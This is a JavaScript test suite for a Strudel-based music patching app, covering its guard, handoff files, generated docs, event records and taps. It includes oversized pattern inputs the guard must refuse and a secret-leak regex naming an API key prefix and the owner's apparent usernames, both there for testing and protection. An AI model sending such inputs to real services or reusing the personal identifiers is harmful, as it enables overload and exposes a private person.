    { const len = async (steps) => { const g = eg(), mel = mn('melody', 0, 0, { scale: 'off', steps }), sy = mn('synth', 0, 0, { wave: 'sawtooth' }), o = mn('output', 0, 0, {}); g.nodes.push(mel, sy, o);
        mel.params.cells = mel.params.cells.map((c, i) => ({ ...c, n: ['c3', 'e3', 'g3', 'b3'][i % 4] })); const W = (a, b) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port: 'in' } }); W(mel, sy); W(sy, o); normalize(g);
        const code = compile(g).code, hs = (await evaluate(code, false)).queryArc(0, 4).filter((h) => h.hasOnset()), first = hs.sort((a, b) => a.whole.begin.valueOf() - b.whole.begin.valueOf())[0], t = imp(code);
        return { stepLen: first.whole.end.sub(first.whole.begin).toFraction(), notes: hs.length, same: !t.report.skipped.length && (await evs(code)) === (await evs(compile(t.graph).code)), mode: mel.params.mode }; };
      const r4 = await len(4), r8 = await len(8), r16 = await len(16);
      check('Melody Sequencer: a new one is in steady-pace mode, and 4, 8 and 16 steps all play each step for 1/8 of a cycle (4 steps loop twice a cycle, 16 take two cycles), and read back the same' + JSON.stringify([r4, r8, r16]), r4.mode === 'pace' && [r4, r8, r16].every((r) => r.stepLen === '1/8' && r.same) && r4.notes === 4 * 8 && r8.notes === 8 * 4 && r16.notes === 16 * 2); }
    // F5: asked again after the evaluator is ready and after the pattern is evaluated
    { let n = 0, err = null; try { await qe('$: note(60)', { to: 1, admit: () => ++n < 2 }); } catch (e) { err = e; }
      check('0008 F5: admission is asked again after the evaluator is built and before the query: a read that is turned down then is declined', err && err.declined === true && n === 2);
      let n2 = 0, err2 = null; try { await qe('$: note(60)', { to: 1, admit: () => ++n2 < 3 }); } catch (e) { err2 = e; }
      check('0008 F5: and once more after the pattern is evaluated', err2 && err2.declined === true && n2 === 3); }
    // F4: a link and a library entry count the same bytes (UTF-8), and the shipped files have a stated size
    { const { LIMITS: LM } = await import('../src/validate.js'), { LIBRARY_MAX_BYTES: LMB } = await import('../src/library.js'), { statSync, readdirSync: rd } = await import('node:fs');
      const g = eg(); const o = mn('output', 0, 0, {}); g.nodes.push(o); for (let i = 0; i < 330; i++) g.nodes.push(mn('codesource', 0, 0, { code: '// ' + '漢'.repeat(3600) + '\nnote(60)' }));
      const r = cb(JSON.parse(JSON.stringify(g)));
      check('0008 F4: a board of many-byte characters is counted in bytes, so a library file cannot be larger than a link may be', !!r.error && /larger|too/.test(r.error));
      const dir = new URL('../library/', import.meta.url), sizes = rd(dir).filter((f) => f.endsWith('.json')).map((f) => statSync(new URL(f, dir)).size);
      check('0008 F4: every file in library/ is under the size of one board, and all together under the library limit (checked on the raw files, before they are bundled)', sizes.every((z) => z <= LM.bytes) && sizes.reduce((a, b) => a + b, 0) <= LMB); }
  }
  // 0009 follow-up: function arguments are counted by the guard's density estimate (they counted as nothing before)
  { const { guardCode: gc, isTooDense: dense } = await import('../src/guard.js');
    const many = (n, f) => '$: s("bd*16")' + Array.from({ length: n }, () => `.superimpose(x=>x.fast(${f}))`).join('');
    check('guard: a chain of superimpose(x=>x.fast(n)) calls is refused once together they pass the limit, and one small one is not', dense(gc(many(20, 64))) && !gc(many(1, 8)));
    check('guard: jux(rev) and a plain superimpose count as doubling but stay far under the limit', !gc('$: s("bd*16 sd*16").jux(rev).superimpose(x=>x.late(.01))'));
    check('guard: echoWith(n, ...) multiplies by n and its function', dense(gc('$: s("bd*64").echoWith(40, 1/16, x=>x.fast(2))')) && !gc('$: s("bd*4").echoWith(3, 1/8, x=>x.gain(.5))'));
    check('0010 F1: plyWith counts its function once per copy (count 11 and 15 with x.fast(2) are refused), and small ones pass', dense(gc('$: s("bd").plyWith(11,x=>x.fast(2))')) && dense(gc('$: s("bd").plyWith(15,x=>x.fast(2))')) && !gc('$: s("bd*4").plyWith(3,x=>x.gain(.8))') && !gc('$: s("bd").plyWith(8,x=>x.fast(2))'));
    check('0010 F3: replacement callbacks are not stacked: seven every(2,x=>x.slow(2)) and seven every(2,x=>x.rev()) pass, an every that really multiplies still counts', !gc('$: note("c3*16").s("sine")' + '.every(2,x=>x.slow(2))'.repeat(7)) && !gc('$: note("c3*16").s("sine")' + '.every(2,x=>x.rev())'.repeat(7)) && dense(gc('$: s("bd*16")' + '.every(2,x=>x.fast(8))'.repeat(3))));
    check('0010 F4: a struct pattern counts as the pattern\'s own events: struct("x*64").fast(64) is refused like s("bd*64").fast(64), and ordinary structs pass', dense(gc('$: s("bd").struct("x*64").fast(64)')) && dense(gc('$: s("bd*64").fast(64)')) && !gc('$: s("bd").struct("x ~ x x ~ x x ~").fast(2).gain(.5)'));
    check('guard: a typical stack of ordinary function arguments is not refused', !gc('$: stack(s("bd*4").off(1/8, x=>x.speed(2)), n("0 2 4 7").s("sawtooth").every(4, x=>x.fast(2)), s("hh*8").sometimes(x=>x.speed(1.5)))')); }
  // 0010 F2: a velocity pattern on a different clock than the notes keeps the line as written; one on the same clock still becomes modules
  {
    const lines = ['$: note("[c3 d3 e3 f3]/0.5").velocity("0.2 0.8 0.4 0.6").s("sine")', '$: note("c3 d3 e3 f3").velocity("[0.2 0.8 0.4 0.6]/0.5").s("sine")', '$: note("[c3 d3 e3 f3]/0.5").velocity("[0.2 0.8 0.4 0.6]/0.5").s("sine")', '$: note("[c3 d3 e3 f3 g3 a3 b3 c4 d4 e4 f4 g4]/1.5").velocity("[0.2 0.8 0.4 0.6 0.2 0.8 0.4 0.6 0.2 0.8 0.4 0.6]/1.5").s("sine")', '$: note("<c3 d3 e3 f3>").velocity("0.2 0.8").s("sine")'];
    const bad = []; for (const line of lines) { const t = imp(line), a = await evs(line), b = await evs(compile(t.graph).code); if (String(a).startsWith('ERROR') || a !== b) bad.push(line.slice(3, 80)); }
    check('0010 F2: velocity on a different clock than the notes plays the same after import' + (bad.length ? ' ' + JSON.stringify(bad) : ''), bad.length === 0);
    check('0010 F2: matching clocks (both [..]/1.5 on 12 steps) still become a Melody Sequencer', imp(lines[3]).graph.nodes.some((n) => n.type === 'melody'));
  }
  // the module list itself
  const { MODULES: MM } = await import('../src/modules.js');
  check('The ten new modules are in the module list, each with a plain-language description, and can be muted (they pass the sound through)', ['mask', 'chop', 'loopat', 'when', 'superimpose', 'off', 'jux', 'echo', 'iter', 'addnotes', 'segment', 'linger', 'hurry', 'chunk', 'inside', 'press', 'palindrome'].every((k) => MM[k] && MM[k].blurb.length > 40 && MM[k].cat === 'transform'));
}


// ---------- the handoff tool ----------
{
  const H = await import('./handoff.mjs');
  const req = 'x'.repeat(80), fm = (o = {}) => { const m = { id: '0007', title: 'T', from: 'claude', to: 'codex', status: 'open', created: '2026-11-25', refs: 'README.md', ...o }; return '---\n' + Object.entries(m).map(([k, v]) => `${k}: ${v}`).join('\n') + '\n---\n'; };
  const file = (meta, resp = '', disp = '', request = req) => fm(meta) + `## Request\n${request}\n\n## Response\n<!-- note -->\n${resp}\n\n## Disposition\n${disp}\n`;
  const ok = (name, text, errRe) => { const r = H.validate('0007-t.md', text); return errRe ? r.errs.some((e) => errRe.test(e)) : !r.errs.length; };
  check('Handoff: a well-formed open handoff validates; the front matter, id, status and from/to are checked', ok('', file({})) && ok('', file({ id: '0008' }), /does not match the file name/) && ok('', file({ status: 'maybe' }), /not one of/) && ok('', file({ to: 'claude' }), /same/) && ok('', file({ created: 'today' }), /YYYY-MM-DD/) && ok('', file({ refs: 'nope/missing.md' }), /does not exist/));
  check('Handoff: answered needs a real Response, ingested needs a Disposition that decides each finding, and an unfilled template is refused', ok('', file({ status: 'answered' }), /Response is empty/) && ok('', file({ status: 'answered' }, 'A real answer with enough words to count as written text.')) && ok('', file({ status: 'ingested' }, 'A real answer with enough words to count as written text.'), /Disposition is empty/) && ok('', file({ status: 'ingested' }, 'A real answer with enough words to count as written text.', 'F1: reviewed, will think about it later maybe'), /accepted, rejected, deferred/) && ok('', file({ status: 'ingested' }, 'A real answer with enough words to count as written text.', 'F1: accepted - it goes into ROADMAP section 4.')) && ok('', file({}, '', '', '<one paragraph: the question>' + req), /still the template/));
  const text = file({ status: 'open' }, '', ''), r = H.parseHandoff(text);
  check('Handoff: dates are the local calendar date, not UTC', H.localDate(new Date(2026, 10, 25, 23, 30)) === '2026-11-25' && H.localDate(new Date(2026, 0, 5, 0, 10)) === '2026-01-05');
  check('Handoff: sections and the status line can be replaced without touching the rest, ids count up, names are slugs, the index lists every file', r.order.join() === 'Request,Response,Disposition' && H.setMeta(text, 'status', 'answered').includes('status: answered') && H.parseHandoff(H.replaceSection(text, 'Response', 'New answer here.')).sections.Response.includes('New answer here.') && H.parseHandoff(H.replaceSection(text, 'Response', 'New answer here.')).sections.Request.includes(req) && H.nextId(['0001-a.md', '0004-b.md']) === '0005' && H.nextId([]) === '0001' && H.slug('Roadmap: review!') === 'roadmap-review' && /\| \[0001\]\(0001-a.md\) \| T \| claude -> codex \| open \|/.test(H.indexMarkdown([{ id: '0001', file: '0001-a.md', title: 'T', from: 'claude', to: 'codex', status: 'open', created: '2026-11-25' }])));
}


// ---------- documentation for people, search engines and AI assistants ----------
{
  const { readFileSync } = await import('node:fs');
  const A = await import('../src/aidocs.js');
  const { MODULES: MM } = await import('../src/modules.js');
  const { guardCode: gc } = await import('../src/guard.js');
  const site = 'https://example.test', files = A.siteFiles(site), byUrl = new Map(files.filter((f) => f.url).map((f) => [f.url, f]));
  const docs = A.allModuleDocs();
  check('Docs: every module has its own page and a plain-language description in the full text', Object.keys(MM).every((t) => byUrl.has(`/modules/${A.slugOf(t)}/`)) && docs.length === Object.keys(MM).length && docs.every((d) => d.blurb.length > 20) && Object.values(MM).every((d) => A.llmsFullTxt(site).includes(d.title)));
  const llms = A.llmsTxt(site), links = [...llms.matchAll(/\]\((https:\/\/example\.test([^)]*))\)/g)].map((m) => m[2]);
  check('Docs: llms.txt is a title, a one-paragraph summary and links, and every link points at a file the site really has', /^# Patchboard\n\n> /.test(llms) && links.length >= 6 && links.every((u) => u === '/' || byUrl.has(u)) && /unofficial/i.test(llms));
  const sm = files.find((f) => f.path === 'sitemap.xml').content, locs = [...sm.matchAll(/<loc>([^<]*)<\/loc>/g)].map((m) => m[1]);
  check('Docs: the sitemap lists every page once, and robots.txt points at it and welcomes crawlers', files.filter((f) => f.path.endsWith('.html')).every((f) => locs.includes(site + f.url)) && new Set(locs).size === locs.length && /^<\?xml/.test(sm) && /Sitemap: https:\/\/example\.test\/sitemap\.xml/.test(files.find((f) => f.path === 'robots.txt').content) && /Allow: \//.test(files.find((f) => f.path === 'robots.txt').content));
  const pages = files.filter((f) => f.path.endsWith('.html'));
  const ldOk = (html) => { const m = /<script type="application\/ld\+json">([\s\S]*?)<\/script>/.exec(html); try { return !!m && JSON.parse(m[1])['@context'] === 'https://schema.org'; } catch { return false; } };
  check('Docs: every page has a title, description, canonical address, valid structured data and the unofficial notice, and text from modules is escaped', pages.every((f) => /<title>[^<]+<\/title>/.test(f.content) && /<meta name="description" content="[^"]{10,}"/.test(f.content) && new RegExp(`<link rel="canonical" href="${site}${f.url}"`).test(f.content) && ldOk(f.content) && /unofficial/i.test(f.content) && !/<script(?! type="application\/ld\+json")/i.test(f.content)));
  const idx = readFileSync(new URL('../index.html', import.meta.url), 'utf8');
  check('Docs: the app page itself describes the app to crawlers that do not run scripts (structured data, canonical, a noscript summary with links)', ldOk(idx) && /<link rel="canonical"/.test(idx) && /<noscript>[\s\S]*href="\/about\/"[\s\S]*<\/noscript>/.test(idx) && /"@type":"SoftwareApplication"/.test(idx));
  const withEx = docs.filter((d) => d.example);
  check('Docs: the code examples are really what the board writes, and they pass the guard', withEx.length > 55 && withEx.every((d) => !gc(d.example)) && docs.find((d) => d.type === 'mask').example.includes('.mask('));
  const pack = A.chatPack('$: s("bd*4").bank("RolandTR909")');
  check('Docs: the Copy-for-an-AI-chat text holds the board code, how it works and the module list, and nothing private', pack.includes('s("bd*4").bank("RolandTR909")') && /unofficial/i.test(pack) && pack.includes(`Modules (${docs.length})`) && pack.length < 20000 && !/sk-ant|api[_ -]?key|localStorage/i.test(pack) && A.chatPack('').includes('the board is empty'));
  const all = files.map((f) => f.content).join('\n');
  check('Docs: no generated file mentions a key, a token or the owner\'s files', !/sk-ant|localStorage\.|Users\/frason|jfrasier/i.test(all));
}


// ---------- a picture or a download list must never touch a live Slider ----------
{
  const { queryPatch } = await import('../src/snapshot.js');
  const { sliderValues } = await import('../src/slider.js');
  const code = 'setcpm(120/4)\n$: note("c3").s("sine").lpf(slider(800,20,20000))';
  await evaluate(code, false);   // the player has the slider: its value is in the player's store
  const id = Object.keys(sliderValues).pop();
  sliderValues[id] = 4321;       // the person has moved it
  const original = globalThis.sliderWithID, player = (n) => `player:${n}`; globalThis.sliderWithID = player;
  const ev = await queryPatch(code, 1);
  check('Slider: an offline query (pictures, sound lists) leaves the live Slider where the person put it', sliderValues[id] === 4321 && ev.length === 1);
  check('Slider: and it puts the player\'s own sliderWithID back, so the live Slider stays connected to the sound', globalThis.sliderWithID === player);
  globalThis.sliderWithID = original;   // the rest of the suite evaluates sliders with the one it set up
}


// ---------- the event record and the raw cable tap ----------
{
  const { readFileSync } = await import('node:fs');
  const E = await import('../src/events.js');
  const { compileTap } = await import('../src/compile.js');
  const { queryEvents } = await import('../src/snapshot.js');
  const { LESSONS: LS } = await import('../src/starters.js');
  const { emptyGraph: eg, makeNode: mn, wiresInto: wi } = await import('../src/graph.js');
  const hapsOf = async (code, a, b) => (await evaluate(code, false)).queryArc(a, b);
  const code1 = '$: note("c3 e3 g3").s("sine").lpf(800).clip(.5).release(.2).pan(.25).orbit(3)';
  const rec = E.recordFromHaps(await hapsOf(code1, 0, 1), { from: 0, to: 1, code: code1 });
  check('Events: positions are exact fractions (a triplet is 1/3, not 0.333...), and every control is kept (filter, release, pan, orbit), with the span, kind and revision', rec.events.length === 3 && rec.events[1].at[0] === 1 && rec.events[1].at[1] === 3 && rec.events.every((e) => e.controls.release === 0.2 && e.controls.pan === 0.25 && e.controls.orbit === 3 && e.controls.cutoff === 800 && e.controls.clip === 0.5) && rec.v === 1 && rec.kind === 'queried' && rec.span.to === 1 && rec.revision === E.revisionOf(code1) && E.revisionOf(code1) !== E.revisionOf(code1 + ' ') && JSON.parse(JSON.stringify(rec)).events.length === 3);
  const core = JSON.parse(readFileSync(new URL('../node_modules/@strudel/core/package.json', import.meta.url))).version, web = JSON.parse(readFileSync(new URL('../node_modules/@strudel/web/package.json', import.meta.url))).version;
  check('Events: the record names the Strudel build it was made with (and that name is kept in step with the installed packages)', E.ENGINE_ID.includes(core) && E.ENGINE_ID.includes(web));
  const slow = '$: note("c3").s("sine").slow(2)', c2 = E.recordFromHaps(await hapsOf(slow, 0.5, 1.5), { from: 0.5, to: 1.5, code: slow });
  check('Events: an event that began before the span, or ends after it, is reported as carried in or out, never silently cut', c2.events.length === 1 && c2.events[0].carry === 'both' && E.onsets(c2).length === 0 && E.bounds(c2).carryIn === 1 && E.bounds(c2).carryOut === 1 && c2.events[0].dur[0] / c2.events[0].dur[1] === 2);
  const t1 = E.recordToTake(rec, { bpm: 120, beatsPerBar: 4, grid: 4 });
  check('Events -> Take: a lossy conversion says so (filter and release are lost, the triplet is snapped and by how much), and the note length is the slot times the clip (the release is not added)', !t1.report.lossless && t1.report.controlsLost.includes('cutoff') && t1.report.controlsLost.includes('release') && t1.report.snapped >= 2 && t1.report.maxSnapBeats > 0.08 && Math.abs(t1.take.events[0].d - 2 / 3) < 1e-9 && Math.abs(t1.take.events[1].t - 4 / 3) < 1e-9);
  const clean = E.recordFromHaps(await hapsOf('$: note("c3 e3 g3 b3")', 0, 1), { from: 0, to: 1 }), t2 = E.recordToTake(clean, { grid: 4 });
  check('Events -> Take: a plain melody on the grid converts with nothing lost, and the report says lossless', t2.report.lossless && t2.report.exactNotes && t2.take.events.length === 4 && t2.take.events.map((e) => e.n).join() === '48,52,55,59' && t2.take.events.map((e) => e.t).join() === '0,1,2,3');
  const hits = E.recordToTake(E.recordFromHaps(await hapsOf('$: s("bd sd")', 0, 1), { from: 0, to: 1 }), {});
  check('Events -> Take: sample hits have no note, so none are invented: they are counted as left out', hits.take.events.length === 0 && hits.report.noNote === 2 && !hits.report.lossless);
  const live = await queryEvents('setcpm(120/4)\n$: note("c3 e3").s("sine").release(.3)', { from: 2, to: 4 });
  check('Events: the offline query returns a full record for any range (positions inside the range, every control, the revision)', live.events.length === 4 && live.events.every((e) => E.num(e.at) >= 2 && E.num(e.at) < 4 && e.controls.release === 0.3) && live.span.from === 2 && live.revision.length === 8);

  // ---- the raw tap ----
  const evs = async (c) => (await evaluate(c, false)).queryArc(0, 4).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()}-${h.whole.end.toFraction()} ${JSON.stringify(Object.fromEntries(Object.entries(h.value).filter(([k]) => k !== 'color').sort().map(([k, v]) => [k, typeof v === 'number' ? Math.round(v * 1e4) / 1e4 : v])))}`).sort().join('|');
  const mk = () => { const g = eg(), N = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b, port = 'in') => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } }); return { g, N, W }; };
  {
    const { g, N, W } = mk(), a = N('notetext', { text: 'c3 e3 g3 b3' }), sl = N('slow', { n: 2 }), sy = N('synth', { wave: 'sawtooth' }), out = N('output');
    W(a, sl); W(sl, sy); W(sy, out);
    const t = compileTap(g, sl.id), t2 = compileTap(g, sy.id);
    check('Tap: the tap after a module is exactly that module\'s pattern (before the instrument), and the one after the instrument has the sound; what lies downstream is named', (await evs(t.code)) === (await evs('$: note("c3 e3 g3 b3").slow(2)')) && (await evs(t2.code)) === (await evs('$: note("c3 e3 g3 b3").slow(2).s("sawtooth")')) && t.outside.downstream.join() === 'Instrument' && t2.outside.downstream.length === 0);
  }
  {
    const { g, N, W } = mk(), a = N('notetext', { text: 'c3 e3' }), sl = N('slow', { n: 2 }), fa = N('fast', { n: 2 }), s1 = N('synth', { wave: 'sawtooth' }), s2 = N('synth', { wave: 'triangle' }), out = N('output');
    W(a, sl); W(a, fa); W(sl, s1); W(fa, s2); W(s1, out); W(s2, out);
    check('Tap: a source that feeds two chains gives the same events whichever chain you look at, and each chain\'s tap is its own', (await evs(compileTap(g, a.id).code)) === (await evs('$: note("c3 e3")')) && (await evs(compileTap(g, sl.id).code)) === (await evs('$: note("c3 e3").slow(2)')) && (await evs(compileTap(g, fa.id).code)) === (await evs('$: note("c3 e3").fast(2)')));
  }
  {
    const { g, N, W } = mk(), a = N('notetext', { text: 'c3 e3' }), b = N('notetext', { text: 'g2' }), s1 = N('synth', { wave: 'sawtooth' }), s2 = N('synth', { wave: 'sawtooth' }), mx = N('mixer', { n: 2 }), out = N('output', { mvol: 0.5 });
    mx.params.strips[0].mute = true; mx.params.strips[1].vol = 0.2;
    W(a, s1); W(b, s2); W(s1, mx, 'in1'); W(s2, mx, 'in2'); W(mx, out);
    const t = compileTap(g, s1.id), ev = (await hapsOf(t.code, 0, 1)).filter((h) => h.hasOnset());
    check('Tap: a raw tap ignores the Mixer strip (muted, quiet) and the master volume, and says that they exist outside it', ev.length === 2 && ev.every((h) => h.value.postgain === undefined) && t.outside.mixer && t.outside.master && (await evs(t.code)) === (await evs('$: note("c3 e3").s("sawtooth")')));
  }
  {
    const { g, N, W } = mk(), a = N('notetext', { text: 'c3 e3 g3 b3' }), sy = N('synth', { wave: 'sawtooth' }), wv = N('wave', { shape: 'sine', min: 0.25, max: 0.75, slow: 4 }), out = N('output');
    W(a, sy); W(sy, out); g.wires.push({ id: 'pw', from: { node: wv.id, port: 'out' }, to: { node: sy.id, port: 'p:gain' } });
    const t = compileTap(g, sy.id);
    check('Tap: parameter cables upstream are followed (a Wave driving the gain is in the tap and moves the gain in step)', /gain\(sine\.range\(0\.25, 0\.75\)\.slow\(4\)\)/.test(t.code) && (await evs(t.code)) === (await evs(compile(g).code)));
  }
  {   // every lesson that has one neutral master and no Mixer or Duck: the taps of its voices together are exactly what the whole board plays
    let checked = 0, bad = [];
    for (const l of LS) {
      const g = l.graph(), out = g.nodes.find((n) => n.type === 'output');
      if (!out || out.params.mvol !== 1 || out.params.mphaser > 0 || out.params.mtrem > 0 || g.nodes.some((n) => ['mixer', 'duck'].includes(n.type))) continue;
      const voices = wi(g, out.id, 'in').map((w) => w.from.node); if (!voices.length) continue;
      const whole = await evs(compile(g).code), parts = [];
      for (const id of voices) { const t = compileTap(g, id); if (t.error) { bad.push(l.id + ': ' + t.error); continue; } parts.push(...(await evs(t.code)).split('|').filter(Boolean)); }
      checked++;
      if (parts.sort().join('|') !== whole) bad.push(l.id);
    }
    check(`Tap: for the ${checked} lessons with a neutral master and no Mixer or Duck, the raw taps of the voices together play exactly what the whole board plays`, checked > 10 && bad.length === 0);
    if (bad.length) console.log('   differs:', bad.slice(0, 5).join(', '));
  }
}


// ---------- the test board keeps working ----------
{
  const { readFileSync } = await import('node:fs');
  const { validateShape: vs, normalize: nz, wiresInto: wi } = await import('../src/graph.js');
  const { compileTap } = await import('../src/compile.js');
  const { guardCode: gc } = await import('../src/guard.js');
  const g = JSON.parse(readFileSync(new URL('../tools/test-board.patchboard.json', import.meta.url), 'utf8'));
  vs(g);
  const removed = nz(g), types = new Set(g.nodes.map((n) => n.type));
  const out = g.nodes.find((n) => n.type === 'output'), r = compile(g);
  g.nodes.forEach((n) => { n.muted = false; });
  const all = compile(g);
  const counts = [];
  for (const gr of g.groups) { const head = wi(g, out.id, 'in').find((w) => gr.nodes.includes(w.from.node)).from.node; counts.push((await evaluate(compileTap(g, head).code, false)).queryArc(0, 4).filter((h) => h.hasOnset()).length); }
  check('Test board: loads with no cable removed, uses all ten new modules and the multi-input Slow and Fast, and the guard accepts its code', !removed.length && ['mask', 'chop', 'loopat', 'when', 'superimpose', 'off', 'jux', 'echo', 'iter', 'addnotes', 'slow', 'fast', 'djf'].every((t) => types.has(t)) && !gc(r.code) && !gc(all.code) && g.groups.length === 9);
  const FT = (await import('../src/starters.js')).LESSONS.find((l) => l.id === 'feature-test'), ftGraph = FT && FT.graph(), LL = (await import('../src/starters.js')).LESSONS;
  const idxHtml = readFileSync(new URL('../index.html', import.meta.url), 'utf8'), teaching = LL.filter((l) => l.id !== 'feature-test').length;
  check('Test board: it is also the last lesson, "45 · Feature test", with exactly the same board (every module, setting, cable and group) as the file, and the lesson counts in the docs ignore it', !!FT && LL[LL.length - 1] === FT && FT.title === `${LL.length} · Feature test` && JSON.stringify(ftGraph) === JSON.stringify(JSON.parse(readFileSync(new URL('../tools/test-board.patchboard.json', import.meta.url), 'utf8'))) && ftGraph.groups.length === 9 && idxHtml.includes(`${teaching} short lessons`));
  check('Test board: every group plays something, and the DJ filter warns once its group is unmuted', counts.length === 9 && counts.every((n) => n > 0) && all.issues.some((i) => /DJ filter filters the whole orbit/.test(i.msg)));
}


// ---------- the event record, adversarial cases (handoff 0002, findings 1 to 3) ----------
{
  const E = await import('../src/events.js');
  const hapsOf = async (code, a, b) => (await evaluate(code, false)).queryArc(a, b);
  const rec = async (c, a = 0, b = 1) => E.recordFromHaps(await hapsOf(c, a, b), { from: a, to: b, code: c });
  const v = await rec('$: note("c3").velocity(".2 .8")'), two = await rec('$: stack(note("c3"), note("c3"))');
  check('Events: a control changing part-way through one event is not a second attack (one onset, said so), while two real simultaneous notes stay two', E.onsets(v).length === 1 && v.warnings.some((w) => /folded/.test(w)) && E.onsets(two).length === 2);
  const silent = E.recordToTake(await rec('$: note(60).gain(0)'));
  check('Events -> Take: a silent note (gain 0) is not invented as a quiet one: it is left out and counted', silent.take.events.length === 0 && silent.report.silent === 1 && !silent.report.lossless);
  const fine = E.recordToTake(await rec('$: note(60.4).fast(128)'), { beatsPerBar: 4 });
  check('Events -> Take: a fractional pitch and notes shorter than a Take can hold are reported (not lossless)', fine.report.detuned === 128 && fine.report.tooShort === 128 && !fine.report.exactNotes && !fine.report.lossless && fine.report.maxCents === 40);
  const carried = E.recordToTake(await rec('$: note("c3").s("sine").slow(2)', 0.5, 1.5), { beatsPerBar: 4 });
  check('Events -> Take: a note carried across the edges of the span is rebased to beat 0, clipped to the span, and counted as clipped', carried.take.events.length === 1 && carried.take.events[0].t === 0 && Math.abs(carried.take.events[0].d - 4) < 1e-9 && carried.report.clipped === 1 && !carried.report.exactNotes);
  const hm = await rec('$: note("c3").s("user").partials([1,.5,.25])');
  check('Events: a short list control (Harmonics partials) is kept, and nothing that was left out disappears without a warning', JSON.stringify(hm.events[0].controls.partials) === '[1,0.5,0.25]' && E.recordToTake(hm).report.controlsLost.includes('partials'));
  const clip = E.recordToTake(await rec('$: note("c3").clip(.2)'), { beatsPerBar: 4 });
  check('Events -> Take: the note length is the slot times the clip (a clip of .2 on a whole-cycle note is 0.8 beat, not 4), and the clip is not reported as lost', Math.abs(clip.take.events[0].d - 0.8) < 1e-9 && !clip.report.controlsLost.includes('clip') && E.gateOf({ dur: [1, 1], controls: { clip: 0.2 } }) === 0.2);
  const big = E.pairOf({ n: 2n ** 70n, d: 3n, s: 1n });
  check('Events: a position too large for an exact fraction is marked approximate, and ordinary ones are exact', big.exact === false && E.pairOf({ n: 1n, d: 3n, s: 1n }).exact === true && E.pairOf({ n: 1n, d: 3n, s: -1n }).p[0] === -1);
  const merged = E.recordToTake({ span: { from: 0, to: 1 }, warnings: [], events: [{ at: [0, 1], dur: [1, 4], controls: { note: 60, velocity: 0.3 } }, { at: [0, 1], dur: [1, 4], controls: { note: 64, velocity: 0.9 } }] }, { beatsPerBar: 4, grid: 4 });
  check('Events -> Take: simultaneous notes that the writer would merge to one velocity are reported', merged.report.emitted.changed === 1 && merged.report.emitted.extra === 1 && !merged.report.exactNotes);   // the quiet note comes out loud: compared note for note, not by a counter
}


// ---------- the tap and the x-ray, adversarial cases (handoff 0002, findings 4 to 6, 8) ----------
{
  const { compileTap } = await import('../src/compile.js');
  const { queryEvents } = await import('../src/snapshot.js');
  const { summarize } = await import('../src/xray.js');
  const { emptyGraph: eg, makeNode: mn } = await import('../src/graph.js');
  const mk = () => { const g = eg(), N = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b, port = 'in') => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } }); return { g, N, W }; };
  {
    const { g, N, W } = mk(), a = N('notetext', { text: 'c3' }), sy = N('synth', { wave: 'sine' }), sl = N('slider', { value: 0.25, min: 0, max: 1 }), out = N('output');
    W(a, sy); W(sy, out); W(sl, out, 'p:mvol');
    const t = compileTap(g, sy.id);
    check('Tap: a Slider driving the master volume is not part of a raw tap, and the tap says a master control exists', !/postgain/.test(t.code) && t.outside.master);
  }
  {
    const { g, N, W } = mk(), a = N('notetext', { text: 'c3' }), b = N('notetext', { text: 'e3' }), s1 = N('synth', { wave: 'sine' }), s2 = N('synth', { wave: 'sine' }), o1 = N('orbit', { n: 2 }), o2 = N('orbit', { n: 2 }), o3 = N('orbit', { n: 3 }), c = N('notetext', { text: 'g3' }), s3 = N('synth', { wave: 'sine' }), out = N('output');
    W(a, s1); W(s1, o1); W(o1, out); W(b, s2); W(s2, o2); W(o2, out); W(c, s3); W(s3, o3); W(o3, out);
    check('Tap: parts on the same orbit number are named as sharing it (their reverb, delay and DJ filter are shared); a part on its own orbit is not', compileTap(g, o1.id).outside.sharedOrbit.join() === '2' && compileTap(g, o1.id).outside.orbit && compileTap(g, o3.id).outside.sharedOrbit.length === 0 && !compileTap(g, o3.id).outside.orbit);
  }
  const rec = { v: 1, span: { from: 0, to: 4 }, warnings: [], events: Array.from({ length: 150000 }, (_, i) => ({ at: [i, 1], dur: [1, 1], controls: { note: 40 + (i % 40) } })) };
  const sum = summarize(rec, { outside: { downstream: [], master: false, mixer: false, orbit: true, sharedOrbit: [2] } });
  check('X-ray: a very long record is summarised without overflowing the call, and it says which orbit is shared', /150000 events/.test(sum.line) && /notes/.test(sum.line) && /orbit 2 is also used/.test(sum.notApplied));
  const code = 'setcpm(120/4)\n$: note("c3").s("sine").lpf(slider(800,20,20000))', sid = 'slider_' + (code.indexOf('slider(') + 'slider('.length);
  const withCtx = await queryEvents(code, { from: 0, to: 1, context: { sliders: { [sid]: 123 } } }), plain = await queryEvents(code, { from: 0, to: 1 });
  check('Events: a live Slider value passed as context is applied to that query (and recorded), and the next query starts from the code again', withCtx.events[0].controls.cutoff === 123 && withCtx.context.sliders[sid] === 123 && plain.events[0].controls.cutoff === 800 && plain.context.sliders === undefined && plain.context.cps === 0.5);
  let refused = ''; try { await queryEvents(code, { from: 0, to: 1000 }); } catch (e) { refused = e.message; }
  check('Events: a query may ask for a bounded number of cycles only', /1 to 256 cycles/.test(refused));
}


// ---------- the guard refuses patterns that expand to absurd sizes (handoff 0002, finding 8) ----------
{
  const { guardCode: gc, expandedSize: ex } = await import('../src/guard.js');
  const refused = ['$: s("bd*1000000")', '$: s("[bd*1000]*1000")', '$: s("x!100000")', '$: s("bd").fast(1000000)', '$: s("bd").chop(100000)', '$: note("c3").echo(1000, .1, .5)', '$: s("bd").euclid(5, 100000)'].map((c) => gc(c));
  check('Guard: patterns that expand to millions of events, and absurd counts for fast, chop, echo and euclid, are refused with a reason', refused.every((r) => typeof r === 'string' && /expands to|larger than the limit/.test(r)));
  { const r = ['$: s("hh*2000")', '$: s("bd").fast(2000)', '$: s("hh*64").fast(32)'].map((c) => gc(c)); check('Guard 0007 D19: a chain estimated above 1,024 events per cycle is refused with a plain message that names the way out (a count to lower), and 1,024 itself is allowed', r.every((x) => typeof x === 'string' && /too dense/.test(x) && /Lower /.test(x)) && gc('$: s("hh*1024")') === null); }
